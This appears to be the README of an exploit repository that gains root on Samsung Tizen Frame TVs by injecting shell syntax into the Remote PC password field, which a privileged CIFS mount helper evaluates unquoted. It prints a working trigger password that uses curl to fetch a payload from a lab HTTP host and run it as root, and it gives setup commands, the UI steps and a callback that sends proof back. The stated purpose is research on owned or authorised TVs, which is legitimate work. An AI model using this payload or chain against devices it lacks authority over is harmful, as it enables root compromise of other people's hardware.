# Samsung Frame TV root over Remote PC / CIFS

A no-SDB, no-Developer-Mode root path for Samsung Tizen TVs that expose the
Remote PC app and the vulnerable `/usr/apps/privileged-service/bin/mount.smb.sh`.

This is a separate repo from `frame-tv-unlock` because it does not use Samsung
SDB at all. It uses the TV's own Remote PC feature: an SMB credential typed into
the Remote PC password field is evaluated unquoted by the privileged CIFS mount
helper and runs as `uid=0`.

Status: **static match on a Tizen 10 Frame TV; harness tested locally; not yet
triggered live on the TV.**

## Target evidence

Read-only from the TV (`QN55LS03FAFXZA`, Tizen 10.0.0, build
`T-PTMFAKUC-0100-REL-202609171319`):

| Item | Value |
| --- | --- |
| Remote PC package | `org.tizen.remotepc` 3.6.1 |
| Remote PC RDP strings | `SAMBA_MOUNT`, `startMyContent` |
| Remote PC launcher strings | `Samba::Connect`, `PS_Mount_Cifs`, `username=`, `password=`, `smbpath=` |
| Privileged helper | `/usr/apps/privileged-service/bin/mount.smb.sh` |
| Helper SHA-256 | `37aaf2f05bf714332a6bf8f14b543ac9584a1b9a051341674a74fc0dd753c57e` |
| Helper behavior | substitutes credential-file values into `UTIL_OPT`, then `/bin/bash -c "$UTIL $UTIL_OPT"` |

The helper hash is byte-identical to the helper on the Q60T build where the
injection was live-validated by `sebastianspicker/tiz0wn`.

The same chain was independently described by
[brunner.ninja](https://brunner.ninja/2026/11/07/rooting-samsung-tv-through-a-password-field/)
for a Q70T.

## How it works

1. The TV connects to a disposable RDP host through **Remote PC**.
2. The same username/password is also valid for an SMB share on that host.
3. Opening **Shared Folder** in the Remote PC session makes `remotepc_rdp` send
   `SAMBA_MOUNT`; `remotepc_uilauncher` writes raw `username=`, `password=`,
   `smbpath=` lines and calls the privileged `PS_Mount_Cifs`.
4. `mount.smb.sh` substitutes those values into a shell command and runs it as
   root. Shell syntax in the password is therefore executed as uid 0.
5. The password in this harness fetches `/d/<token>` from the lab's HTTP server
   and sources it as root. The payload writes `/tmp/remotepc-root-proof` on the
   TV and POSTs the same output back to the lab.

The trigger password has the form:

```text
$(/usr/bin/curl${IFS}http://HOST:PORT/d/<token>${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)
```

No literal spaces are used because the Remote PC password field rejects them;
`${IFS}` supplies word separation.

## Requirements

- Docker
- Python 3.10+ (standard library only)
- The TV and the computer running the lab on the same LAN
- The TV must be able to reach the host on:
  - TCP `3389` (RDP)
  - TCP `445` (SMB)
  - TCP `8080` by default (HTTP payload/callback)
- Those ports must be free on the host. In particular, stop any existing SMB
  server (Samba, Windows File Sharing, etc.) before running the lab.

No SDB, Developer Mode, USB stick, firmware write, or kernel exploit is needed.

## Usage

```sh
./run.sh --tv 192.168.1.112
```

The script builds the disposable Docker image, starts xrdp + an SMB2 server +
the HTTP payload server, and prints something like:

```text
Host PC IP : 192.168.1.138
RDP port   : 3389
SMB share  : FRAME
Username   : frame
Password   : $(/usr/bin/curl${IFS}http://192.168.1.138:8080/d/...${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)
```

On the TV:

1. Open **Remote PC** / **PC on TV**.
2. Connect to the displayed **Host PC IP** using username `frame` and the
   displayed password, typed **exactly**.
3. Enable **Shared Folder** / remember credentials if shown, then connect.
4. Once the RDP desktop is visible, reveal the top toolbar with a mouse and
   click **Shared Folder**.
5. Select the `FRAME` share.

When the injection runs, the lab prints the root proof and saves it under
`proofs/remotepc-proof-*.txt`. On the TV the same data is written to
`/tmp/remotepc-root-proof`.

Useful options:

```sh
./run.sh --tv 192.168.1.112 --host 192.168.1.138   # explicit host IP
./run.sh --tv 192.168.1.112 --port 8080             # HTTP port
./run.sh --tv 192.168.1.112 --keep-after-proof      # leave lab running
./run.sh --tv 192.168.1.112 --no-build              # reuse built image
```

## Cleanup

The lab stops its container and HTTP server automatically after receiving the
proof, or on Ctrl-C. The Remote PC profile saved on the TV is temporary; delete
it from the Remote PC UI when finished.

## Troubleshooting

- If the TV times out instead of reaching the RDP/SMB services, check the host
  firewall for inbound TCP `3389`, `445`, and the HTTP port.
- If TCP `445` is already in use on the host, stop the other SMB server first.
  On WSL with mirrored networking, Windows' own SMB service may hold `445`; run
  the lab on another LAN host or free `445` before starting it.
- The password must be entered exactly, including the literal `${IFS}` tokens.

## Verification without SDB

The proof is verified in two independent ways:

- The host receives the `POST /proof/<token>` callback with output from
  `/usr/bin/id` (expected `uid=0(root) ...`).
- If root is already available by another route, `/tmp/remotepc-root-proof` on
  the TV contains the same output and is owned by uid 0.

## Limitations and safety

- This is a LAN-only lab. Do not expose TCP `445`, `3389`, or the HTTP port to
  the internet.
- Use on a TV you own or are authorized to test.
- The trigger requires local TV UI interaction (Remote PC connection, then
  Shared Folder). It is not a remote unauthenticated exploit.
- The helper hash match is strong evidence, but the exact Tizen 10 build has not
  been live-triggered yet. Treat the first run as a test on a TV you can
  recover.
- Root from this route is transient: the command runs per mount action. A
  persistent agent is not installed by this repo.

## Credits

- `sebastianspicker/tiz0wn` (MIT) for the Remote PC/CIFS research, trigger
  character grammar, and lab design.
- `brunner.ninja` for the independent Q70T write-up.
